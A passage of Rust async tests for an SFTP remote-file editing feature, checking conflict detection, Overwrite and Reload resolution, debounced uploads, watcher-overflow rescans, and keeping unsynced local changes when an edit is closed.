    /// When the partial temp file cannot be removed either, the user must be
    /// told where it is - it used to be left behind silently.
    #[cfg(unix)]
    #[tokio::test]
    async fn an_edit_upload_that_cannot_clean_up_names_the_leftover_temp_file() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"precious original");
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.write_fail_at = Some(0);
            knobs.fail_remove_containing = Some(EDIT_TMP_SUFFIX.to_string());
        }
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, vec![b'x'; 100_000]).unwrap();

        let err = upload_edited_file(&sftp, &staged, "/srv/app.conf", None)
            .await
            .expect_err("the write is refused");

        let tmp = opened_temp(&fx);
        assert!(
            err.contains(&format!("temp file left at {tmp}")),
            "the error must say where the leftover is: {err}"
        );
        assert!(fx.exists(&tmp), "it really was left behind");
        assert_eq!(fx.read("/srv/app.conf"), b"precious original");
    }

    /// Editing through a symbolic link must update the file it points at, not
    /// replace the link with a regular file.
    #[cfg(unix)]
    #[tokio::test]
    async fn edit_upload_through_a_symlink_updates_the_target() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/real.conf", b"old");
        fx.symlink("real.conf", "/link.conf");
        let target = sftp.canonicalize("/link.conf").await.unwrap();
        assert_eq!(target, "/real.conf");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"new").unwrap();

        upload_edited_file(&sftp, &staged, &target, None)
            .await
            .unwrap();

        assert_eq!(fx.read("/real.conf"), b"new");
        assert!(
            std::fs::symlink_metadata(fx.path("/link.conf"))
                .unwrap()
                .file_type()
                .is_symlink(),
            "the link must still be a link"
        );
    }

    /// Several saves in quick succession (and the several events of each) are
    /// ONE upload and ONE success event.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_burst_of_change_events_uploads_once_and_reports_once() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"old");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"edited").unwrap();
        let (sync, events) = edit_sync(sftp, &staged, "/srv/app.conf", None).await;

        let tasks: Vec<_> = (0..4)
            .map(|_| tokio::spawn(sync.clone().on_change()))
            .collect();
        for t in tasks {
            t.await.unwrap();
        }

        assert_eq!(
            tmp_opens(&fx),
            1,
            "one upload for the whole burst: {:?}",
            fx.ops()
        );
        assert_eq!(fx.read("/srv/app.conf"), b"edited");
        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0]["ok"], true);
        assert_eq!(events[0]["remote"], "/link.conf");
    }

    /// A failed sync is REPORTED: the event says ok:false and why, so the UI
    /// can tell the user their save did not reach the server.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_failed_sync_emits_an_error_event() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"old");
        fx.knobs.lock().unwrap().write_fail_at = Some(0);
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, vec![b'y'; 50_000]).unwrap();
        let (sync, events) = edit_sync(sftp, &staged, "/srv/app.conf", None).await;

        sync.clone().on_change().await;

        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1);
        assert_eq!(events[0]["ok"], false);
        assert!(
            events[0]["error"].as_str().is_some_and(|e| !e.is_empty()),
            "{events:?}"
        );
        assert_eq!(fx.read("/srv/app.conf"), b"old");
    }

    /// Closing the edit (or the session) before the burst settles cancels the
    /// pending upload.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_stopped_watch_uploads_nothing() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"old");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"edited").unwrap();
        let (sync, events) = edit_sync(sftp, &staged, "/srv/app.conf", None).await;
        sync.stopped.store(true, Ordering::SeqCst);

        sync.clone().on_change().await;

        assert_eq!(tmp_opens(&fx), 0);
        assert!(events.lock().unwrap().is_empty());
        assert_eq!(fx.read("/srv/app.conf"), b"old");
    }

    // ─── A watcher overflow is a rescan ─────────────────────────

    /// notify 7 reports a queue overflow as an EVENT carrying the Rescan flag
    /// (`Ok`, not `Err`), and the old code took it for an unrelated event: a
    /// save whose events were lost in the overflow was never uploaded.
    #[test]
    fn ru6a_a_watcher_overflow_is_a_rescan_not_an_error() {
        use notify::event::{EventKind, Flag};
        let staged = std::ffi::OsStr::new("a.txt");
        let overflow = notify::Event::new(EventKind::Other).set_flag(Flag::Rescan);
        assert!(overflow.need_rescan());
        assert_eq!(
            watch_verdict(Ok(overflow), staged),
            Ok(WatchVerdict::Rescan)
        );
        // A rescan notice that names some other path is a rescan all the same.
        let named = watch_event(EventKind::Any, &["/d/other.txt"]).set_flag(Flag::Rescan);
        assert_eq!(watch_verdict(Ok(named), staged), Ok(WatchVerdict::Rescan));
    }

    /// The save's own events were lost in the overflow; the rescan finds the
    /// staged file differs from what the server holds, and syncs it.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_save_lost_to_a_watcher_overflow_still_syncs() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"original");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"edited while the watcher overflowed").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"original")).await;

        sync.clone().react(WatchVerdict::Rescan).await;

        assert_eq!(
            fx.read("/srv/app.conf"),
            b"edited while the watcher overflowed"
        );
        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0]["ok"], true);
    }

    /// ...and a rescan that finds nothing changed uploads nothing.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_rescan_with_nothing_changed_uploads_nothing() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"same");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"same").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"same")).await;

        sync.clone().react(WatchVerdict::Rescan).await;

        assert_eq!(tmp_opens(&fx), 0, "{:?}", fx.ops());
        assert!(events.lock().unwrap().is_empty());
    }

    // ─── A remote change since the download is a conflict ──────

    /// An edit session opened on `v1`, then the server's copy changed by
    /// someone else and the local copy edited: (sync, events, fixture, the
    /// scratch dir, the staged path).
    #[cfg(unix)]
    async fn conflicted_edit() -> (
        Arc<EditSync>,
        Arc<std::sync::Mutex<Vec<serde_json::Value>>>,
        crate::sftp::testkit::Fixture,
        LocalDir,
        PathBuf,
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        fx.write("/srv/app.conf", b"v2, changed by someone else");
        std::fs::write(&staged, b"my edit").unwrap();
        (sync, events, fx, local, staged)
    }

    /// The next local save used to overwrite the other person's change
    /// without a word. It is a conflict now: nothing is uploaded, and the
    /// event says what the server holds.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_remote_change_since_the_download_is_a_conflict_not_an_overwrite() {
        let (sync, events, fx, _local, _staged) = conflicted_edit().await;

        sync.clone().on_change().await;

        assert_eq!(
            fx.read("/srv/app.conf"),
            b"v2, changed by someone else",
            "the other change was overwritten"
        );
        assert_eq!(tmp_opens(&fx), 0, "{:?}", fx.ops());
        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1, "{events:?}");
        let e = &events[0];
        assert_eq!(
            (e["ok"].as_bool(), e["conflict"].as_bool()),
            (Some(false), Some(true)),
            "{e}"
        );
        assert_eq!(e["editId"], "edit-1");
        assert_eq!(e["remoteSize"], 27);
        assert!(e["remoteModifiedMs"].as_i64().is_some(), "{e}");
        assert_eq!(
            e["error"],
            "link.conf changed on the server since you opened it - choose Overwrite or Reload."
        );
    }

    /// "Overwrite" uploads the local copy over the server's version, and the
    /// session agrees with the server again: the next save goes straight in.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_overwrite_uploads_the_local_copy_and_takes_the_new_baseline() {
        let (sync, events, fx, _local, staged) = conflicted_edit().await;
        sync.clone().on_change().await;
        let id = conflict_id(&events);

        let result = sync
            .clone()
            .resolve(&id, EditResolution::Overwrite)
            .await
            .expect("overwrite");

        assert_eq!(result["action"], "overwrite", "{result}");
        assert_eq!(fx.read("/srv/app.conf"), b"my edit");
        std::fs::write(&staged, b"my second edit").unwrap();
        sync.clone().on_change().await;
        assert_eq!(
            fx.read("/srv/app.conf"),
            b"my second edit",
            "no conflict with our own upload"
        );
        let kinds: Vec<(Option<bool>, Option<bool>)> = events
            .lock()
            .unwrap()
            .iter()
            .map(|e| (e["ok"].as_bool(), e["conflict"].as_bool()))
            .collect();
        assert_eq!(
            kinds,
            vec![
                (Some(false), Some(true)),
                (Some(true), None),
                (Some(true), None)
            ]
        );
    }

    /// "Reload" replaces the local copy with the server's version - and that
    /// rewrite of the staged file is not uploaded back as if it were a save.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_reload_replaces_the_local_copy_and_does_not_upload_it_back() {
        let (sync, events, fx, _local, staged) = conflicted_edit().await;
        sync.clone().on_change().await;
        let id = conflict_id(&events);

        let result = sync
            .clone()
            .resolve(&id, EditResolution::Reload)
            .await
            .expect("reload");

        assert_eq!(result["action"], "reload", "{result}");
        assert_eq!(
            std::fs::read(&staged).unwrap(),
            b"v2, changed by someone else"
        );
        // The watcher sees the reload rewrite the staged file: nothing to send.
        sync.clone().on_change().await;
        assert_eq!(tmp_opens(&fx), 0, "{:?}", fx.ops());
        // A real edit after the reload syncs without a conflict.
        std::fs::write(&staged, b"edited after the reload").unwrap();
        sync.clone().on_change().await;
        assert_eq!(fx.read("/srv/app.conf"), b"edited after the reload");
        let events = events.lock().unwrap();
        assert_eq!(events.len(), 3, "{events:?}");
        assert_eq!(events[0]["conflict"], true);
        assert_eq!(
            (events[1]["ok"].as_bool(), events[1]["reloaded"].as_bool()),
            (Some(true), Some(true))
        );
        assert_eq!(events[2]["ok"], true);
    }

    /// The `conflictId` of the newest conflict event.
    #[cfg(unix)]
    fn conflict_id(events: &Arc<std::sync::Mutex<Vec<serde_json::Value>>>) -> String {
        events
            .lock()
            .unwrap()
            .iter()
            .rev()
            .find(|e| e["conflict"] == true)
            .and_then(|e| e["conflictId"].as_str())
            .map(str::to_string)
            .expect("a conflict event with an id")
    }

    // ─── Resolve needs a pending conflict ────────────────

    /// Overwrite/Reload used to be accepted with no conflict reported at all:
    /// a resolve is refused unless it names the conflict that is pending.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_resolve_is_refused_without_a_pending_conflict() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"local edit").unwrap();
        let (sync, _events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;

        for action in [EditResolution::Overwrite, EditResolution::Reload] {
            let err = sync
                .clone()
                .resolve("made-up", action)
                .await
                .expect_err("nothing to resolve");
            assert_eq!(err, "There is no conflict to resolve for this file.");
        }
        assert_eq!(fx.read("/srv/app.conf"), b"v1");
        assert_eq!(std::fs::read(&staged).unwrap(), b"local edit");
    }

    /// The proven scenario: the event showed Bob's v2, Bob saved v3, and
    /// Alice's Overwrite then replaced v3 without a word. The Overwrite checks
    /// the server again and reports a FRESH conflict instead.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_overwrite_after_another_remote_change_reports_a_fresh_conflict() {
        let (sync, events, fx, _local, _staged) = conflicted_edit().await;
        sync.clone().on_change().await;
        let first = conflict_id(&events);
        fx.write("/srv/app.conf", b"v3 - Bob saved again, longer");

        let result = sync
            .clone()
            .resolve(&first, EditResolution::Overwrite)
            .await
            .expect("a fresh conflict is a result, not an error");

        assert_eq!(fx.read("/srv/app.conf"), b"v3 - Bob saved again, longer");
        assert_eq!(result["ok"], false, "{result}");
        assert_eq!(result["conflict"], true, "{result}");
        let second = conflict_id(&events);
        assert_ne!(second, first, "a new conflict, a new id");
        assert_eq!(result["conflictId"], second.as_str(), "{result}");
        assert_eq!(result["remoteSize"], 28, "{result}");
        // The old id is spent; the new one works.
        assert_eq!(
            sync.clone()
                .resolve(&first, EditResolution::Overwrite)
                .await
                .expect_err("stale id"),
            "That conflict was replaced by a newer one - choose again on the newest message."
        );
        sync.clone()
            .resolve(&second, EditResolution::Overwrite)
            .await
            .expect("overwrite");
        assert_eq!(fx.read("/srv/app.conf"), b"my edit");
        // Resolved: nothing pending any more.
        assert!(sync
            .clone()
            .resolve(&second, EditResolution::Reload)
            .await
            .is_err());
    }

    // ─── A file deleted on the server while edited ──────

    /// Every save used to report "Could not check ... No such file ... Save
    /// again to retry" - forever. It is a conflict ("deleted"), and Overwrite
    /// puts the copy back.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_file_deleted_on_the_server_is_a_conflict_that_overwrite_resolves() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        std::fs::remove_file(fx.path("/srv/app.conf")).unwrap();
        std::fs::write(&staged, b"my edit").unwrap();

        sync.clone().on_change().await;

        let e = events.lock().unwrap().last().cloned().unwrap();
        assert_eq!(e["conflict"], true, "{e}");
        assert_eq!(e["reason"], "deleted", "{e}");
        assert!(
            e["remoteSize"].is_null() && e["remoteModifiedMs"].is_null(),
            "{e}"
        );
        assert!(!fx.exists("/srv/app.conf"));
        let id = conflict_id(&events);
        let err = sync
            .clone()
            .resolve(&id, EditResolution::Reload)
            .await
            .expect_err("nothing to reload");
        assert!(err.contains("deleted on the server"), "{err}");
        sync.clone()
            .resolve(&id, EditResolution::Overwrite)
            .await
            .expect("overwrite puts it back");
        assert_eq!(fx.read("/srv/app.conf"), b"my edit");
    }

    // ─── Reload records the bytes it downloaded ─────────

    /// An editor save landing right after Reload's rename was hashed as if it
    /// were the server's content - recorded as synced, never uploaded.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_an_editor_save_during_reload_is_still_uploaded() {
        let (sync, events, fx, _local, staged) = conflicted_edit().await;
        sync.clone().on_change().await;
        let id = conflict_id(&events);
        let saved_meanwhile = staged.clone();
        RELOAD_HOOKS.lock().unwrap().push((
            "edit-1".to_string(),
            Box::new(move || std::fs::write(&saved_meanwhile, b"typed during the reload").unwrap()),
        ));

        sync.clone()
            .resolve(&id, EditResolution::Reload)
            .await
            .expect("reload");
        sync.clone().on_change().await;

        assert_eq!(fx.read("/srv/app.conf"), b"typed during the reload");
    }

    // ─── The open-time baseline ──────────────────────────

    /// The baseline came from a separate STAT whose failure was swallowed
    /// (`.ok()`): a STAT that failed once left a blank baseline, so the next
    /// save compared with nothing. It is the download's own STAT now - if
    /// that fails, the open fails (nothing is staged); a retry then gets the
    /// real baseline.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_the_open_time_baseline_comes_from_the_download() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1 content");
        fx.knobs.lock().unwrap().stat_refusals_left = 1;
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");

        let err = stage_for_edit(&sftp, "/srv/app.conf", &staged)
            .await
            .err()
            .expect("no session without a baseline");
        assert!(err.contains("Permission denied"), "{err}");
        assert!(!staged.exists(), "nothing staged");
        let edit = stage_for_edit(&sftp, "/srv/app.conf", &staged)
            .await
            .expect("staged");

        let real = std::fs::metadata(fx.path("/srv/app.conf")).unwrap();
        assert_eq!(edit.baseline.size, Some(10));
        assert_eq!(
            edit.baseline.mtime,
            Some(
                real.modified()
                    .unwrap()
                    .duration_since(std::time::UNIX_EPOCH)
                    .unwrap()
                    .as_secs() as u32
            )
        );
        assert_eq!(std::fs::read(&staged).unwrap(), b"v1 content");
    }

    /// A server that reports neither size nor time made every remote change
    /// invisible (unknown == unknown). The content is compared instead.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_without_size_or_time_a_remote_change_is_found_by_content() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        fx.knobs.lock().unwrap().strip_size_mtime = true;
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;

        // Unchanged on the server: the save goes in.
        std::fs::write(&staged, b"edit one").unwrap();
        sync.clone().on_change().await;
        assert_eq!(fx.read("/srv/app.conf"), b"edit one");
        // Changed on the server: a conflict, nothing uploaded.
        fx.write("/srv/app.conf", b"changed by someone");
        std::fs::write(&staged, b"edit two").unwrap();
        sync.clone().on_change().await;
        assert_eq!(
            fx.read("/srv/app.conf"),
            b"changed by someone",
            "{:?} {:?}",
            events.lock().unwrap(),
            fx.ops()
        );
        let last = events.lock().unwrap().last().cloned().unwrap();
        assert_eq!(last["conflict"], true, "{last}");
    }

    // ─── A periodic look at the staged copy ────────────

    /// notify's Windows backend never reports an overflow, so a save whose
    /// events were lost there was never uploaded. A periodic check of the
    /// staged copy syncs it anyway - here with no watcher event at all.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_save_no_watcher_reported_is_synced_by_the_periodic_check() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, _events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        let task = tokio::spawn(periodic_rescan(
            Arc::downgrade(&sync),
            std::time::Duration::from_millis(100),
        ));

        std::fs::write(&staged, b"saved, but no event arrived").unwrap();
        // Both limits only bound a failure, wide for a loaded machine.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
        while fx.read("/srv/app.conf") != b"saved, but no event arrived"
            && std::time::Instant::now() < deadline
        {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
        assert_eq!(fx.read("/srv/app.conf"), b"saved, but no event arrived");
        // Ending the edit ends the check.
        sync.end();
        tokio::time::timeout(std::time::Duration::from_secs(30), task)
            .await
            .expect("the periodic check stops with the edit")
            .unwrap();
    }

    /// A STAT that fails before a sync-back must not turn into a blind upload.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_failed_check_before_a_sync_back_is_reported_not_uploaded() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"my edit").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        fx.knobs
            .lock()
            .unwrap()
            .stat_refused
            .push("/srv/app.conf".to_string());

        sync.clone().on_change().await;

        assert_eq!(fx.read("/srv/app.conf"), b"v1");
        assert_eq!(tmp_opens(&fx), 0, "{:?}", fx.ops());
        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0]["ok"], false);
        assert!(events[0].get("conflict").is_none(), "{}", events[0]);
        let error = events[0]["error"].as_str().unwrap_or_default();
        assert!(
            error.contains("Could not check link.conf on the server")
                && error.contains("not uploaded"),
            "{error}"
        );
    }

    /// Two saves in a row: the second is compared with what the FIRST upload
    /// left on the server, not with the download - no false conflict.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_two_saves_in_a_row_do_not_conflict_with_our_own_upload() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"one").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;

        sync.clone().on_change().await;
        std::fs::write(&staged, b"two, longer").unwrap();
        sync.clone().on_change().await;

        assert_eq!(fx.read("/srv/app.conf"), b"two, longer");
        let events = events.lock().unwrap();
        assert!(
            events.len() == 2 && events.iter().all(|e| e["ok"] == true),
            "{events:?}"
        );
    }

    /// The resolve command's two actions; anything else is refused by name.
    #[test]
    fn ru6a_edit_resolutions_are_overwrite_or_reload() {
        assert_eq!(
            EditResolution::parse("overwrite"),
            Ok(EditResolution::Overwrite)
        );
        assert_eq!(EditResolution::parse("reload"), Ok(EditResolution::Reload));
        assert_eq!(
            EditResolution::parse("merge"),
            Err("Unknown action \"merge\" - expected \"overwrite\" or \"reload\".".to_string())
        );
    }

    // ─── Ending an edit discards its staged copy ────────────────

    /// Closing an edit, closing its session and locking the vault each end the
    /// session (found by its id until then) and discard its staged copy.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_ending_an_edit_session_discards_its_staged_copy() {
        let registry = EditRegistry::new();
        let local = LocalDir::new();
        let mut staged_paths = Vec::new();
        let mut fixtures = Vec::new();
        for (key, session, edit_id) in [
            ("s1:/a", "s1", "edit-a"),
            ("s1:/b", "s1", "edit-b"),
            ("s2:/c", "s2", "edit-c"),
        ] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            let path = local.0.join(edit_id);
            std::fs::write(&path, b"remote secret").unwrap();
            let sync = bare_sync(sftp, session, edit_id, &path);
            registry.insert(
                key.into(),
                EditWatch {
                    session_id: session.into(),
                    watcher: None,
                    sync,
                },
            );
            staged_paths.push(path);
            fixtures.push(fx);
        }
        assert!(registry.find("edit-c").is_some());
        assert!(registry.find("no-such-edit").is_none());

        assert!(registry.stop("s1:/a"));
        assert!(!staged_paths[0].exists());
        assert!(!registry.stop("s1:/a"), "already stopped");
        registry.stop_all_for_session("s1");
        assert!(!staged_paths[1].exists());
        assert!(staged_paths[2].exists(), "another session's edit stays");
        registry.stop_all();
        assert!(!staged_paths[2].exists());
        assert!(registry.find("edit-c").is_none());
    }

    /// A lock of the vault ends every edit. One that is still being opened then comes after
    /// that, and does not stay either. The command needs the app, so this looks at its text.
    #[test]
    fn a_file_that_is_being_opened_at_a_lock_is_not_edited_behind_it() {
        let source = include_str!("sftp.rs");
        let open = source.split("pub async fn sftp_open_for_edit(").nth(1);
        let open = open.unwrap().split("\n}\n").next().unwrap();
        let steps = [
            "let generation = crate::commands::capture_vault_generation(&app)?;",
            ".await?;",
            "crate::commands::require_generation_current(&app, generation)",
            "edits.stop_all_for_session(&session_id);",
        ];
        assert!(steps.map(|step| open.find(step).expect(step)).is_sorted());
    }

    /// An `EditSync` with no baseline and no events, for registry tests.
    #[cfg(unix)]
    fn bare_sync(
        sftp: crate::sftp::session::SftpSession,
        session: &str,
        edit_id: &str,
        path: &std::path::Path,
    ) -> Arc<EditSync> {
        Arc::new(EditSync {
            sftp: Arc::new(sftp),
            session_id: session.into(),
            edit_id: edit_id.into(),
            remote: format!("/{edit_id}"),
            target: format!("/{edit_id}"),
            staged: crate::sftp::StagedCopy::new(path.to_path_buf()),
            mode: None,
            emit: Arc::new(|_| {}),
            stopped: std::sync::atomic::AtomicBool::new(false),
            closing: std::sync::atomic::AtomicUsize::new(0),
            debounce: EditDebounce::new(std::time::Duration::from_millis(80)),
            upload_lock: tokio::sync::Mutex::new(()),
            baseline: std::sync::Mutex::new(RemoteStamp::default()),
            synced: std::sync::Mutex::new(None),
            pending: std::sync::Mutex::new(None),
            retry: SyncRetry::default(),
        })
    }

    // ─── Two opens of one file ──────────────────────────

    /// Two `sftp_open_for_edit` calls for the same file: the second insert
    /// dropped the first watch without ending it - its staged copy lingered and
    /// its saves stopped syncing without a word. A replaced session is ended
    /// properly, and an open session is found by its key (so a second open can
    /// reuse it).
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_a_second_session_for_one_file_ends_the_first_properly() {
        let registry = EditRegistry::new();
        let local = LocalDir::new();
        let (sftp_a, _fa) = crate::sftp::testkit::serve().await;
        let (sftp_b, _fb) = crate::sftp::testkit::serve().await;
        let first_path = local.0.join("first");
        let second_path = local.0.join("second");
        std::fs::write(&first_path, b"x").unwrap();
        std::fs::write(&second_path, b"x").unwrap();
        let first = bare_sync(sftp_a, "s1", "edit-1", &first_path);
        let second = bare_sync(sftp_b, "s1", "edit-2", &second_path);
        let watch = |sync: &Arc<EditSync>| EditWatch {
            session_id: "s1".into(),
            watcher: None,
            sync: sync.clone(),
        };

        registry.insert("s1:/f".into(), watch(&first));
        assert_eq!(
            registry
                .live_for_key("s1:/f")
                .map(|s| s.edit_id().to_string()),
            Some("edit-1".to_string())
        );
        registry.insert("s1:/f".into(), watch(&second));

        assert!(first.is_stopped(), "the replaced session was ended");
        assert!(!first_path.exists(), "its staged copy was discarded");
        assert!(second_path.exists());
        assert_eq!(
            registry.find("edit-2").map(|s| s.edit_id().to_string()),
            Some("edit-2".into())
        );
        assert!(registry.find("edit-1").is_none());
    }

    // ─── "Stop editing" never drops a change the server does not have ─────

    /// The registry key of an [`edit_sync_with`] edit (session `sess`,
    /// `/link.conf`).
    #[cfg(unix)]
    const EDIT_KEY: &str = "sess:/link.conf";

    /// An edit of `/srv/app.conf` that agrees with the server (`v1` on both
    /// sides), registered the way `sftp_open_for_edit` leaves one but with
    /// no watcher - each test makes its saves, and loses its events, itself.
    /// Its saves settle after `window`.
    #[cfg(unix)]
    async fn registered_edit(
        local: &LocalDir,
        window: std::time::Duration,
    ) -> (
        EditRegistry,
        Arc<EditSync>,
        crate::sftp::testkit::Fixture,
        PathBuf,
    ) {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, _events) =
            edit_sync_settling_in(sftp, &staged, "/srv/app.conf", None, Some(b"v1"), window).await;
        let registry = EditRegistry::new();
        registry.insert(
            EDIT_KEY.into(),
            EditWatch {
                session_id: "sess".into(),
                watcher: None,
                sync: sync.clone(),
            },
        );
        (registry, sync, fx, staged)
    }

    /// The edit is still open: registered, running, its copy in place.
    #[cfg(unix)]
    fn still_open(registry: &EditRegistry, sync: &Arc<EditSync>, staged: &std::path::Path) -> bool {
        registry
            .live_for_key(EDIT_KEY)
            .is_some_and(|live| Arc::ptr_eq(&live, sync))
            && !sync.is_stopped()
            && staged.exists()
    }

    /// The edit is closed: gone from the registry, ended, its copy deleted.
    #[cfg(unix)]
    fn closed(registry: &EditRegistry, sync: &Arc<EditSync>, staged: &std::path::Path) -> bool {
        registry.live_for_key(EDIT_KEY).is_none() && sync.is_stopped() && !staged.exists()
    }

    /// "Stop editing" without `force`.
    #[cfg(unix)]
    async fn stop_editing(registry: &EditRegistry) -> serde_json::Value {
        close_edit_in(
            registry,
            EDIT_KEY,
            false,
            std::time::Duration::from_secs(60),
        )
        .await
        .unwrap()
    }

    #[cfg(unix)]
    fn assert_kept(answer: &serde_json::Value, says: &str) {
        assert_eq!(answer["ok"], false, "{answer}");
        assert_eq!(answer["unsynced"], true, "{answer}");
        assert_eq!(answer["error"].as_str(), Some(says), "{answer}");
    }

    /// The message for a copy with changes the server does not have.
    #[cfg(unix)]
    const NOT_ON_THE_SERVER: &str =
        "link.conf has changes that are not on the server. Stop editing and lose them?";

    /// "Stop editing" right after a save - still inside the debounce, so not
    /// uploaded yet - deleted the copy and the save with it, silently. It
    /// asks now, and closes nothing.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_keeps_a_save_still_inside_the_debounce() {
        let local = LocalDir::new();
        // A window no test outlasts: the save is pending all along.
        let (registry, sync, fx, staged) =
            registered_edit(&local, std::time::Duration::from_secs(600)).await;
        std::fs::write(&staged, b"my edit").unwrap();
        let pending = tokio::spawn(sync.clone().react(WatchVerdict::Save));
        let answer = stop_editing(&registry).await;
        assert_kept(&answer, NOT_ON_THE_SERVER);
        assert!(still_open(&registry, &sync, &staged), "nothing was closed");
        assert_eq!(fx.read("/srv/app.conf"), b"v1");
        pending.abort();
    }

    /// A save whose upload failed, or that was held back as a conflict,
    /// exists only in the local copy: closing deleted it.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_keeps_a_save_that_failed_or_conflicted() {
        for conflicted in [false, true] {
            let local = LocalDir::new();
            let (registry, sync, fx, staged) =
                registered_edit(&local, std::time::Duration::from_millis(80)).await;
            if conflicted {
                fx.write("/srv/app.conf", b"changed by someone else meanwhile");
            } else {
                fx.knobs.lock().unwrap().write_fail_at = Some(0);
            }
            std::fs::write(&staged, b"my edit").unwrap();
            sync.clone().react(WatchVerdict::Save).await;
            assert_ne!(fx.read("/srv/app.conf"), b"my edit", "nothing went in");
            let answer = stop_editing(&registry).await;
            assert_kept(&answer, NOT_ON_THE_SERVER);
            assert!(
                still_open(&registry, &sync, &staged),
                "conflicted={conflicted}: nothing was closed"
            );
        }
    }

    /// A save whose watcher event was lost (Windows reports no overflow;
    /// only the 30 s rescan would have found it): the copy changed and
    /// nothing was told. Closing deleted it.
    #[cfg(unix)]
    #[tokio::test]
    async fn rw_fix4_stop_editing_keeps_a_save_whose_watcher_event_was_lost() {
        let local = LocalDir::new();
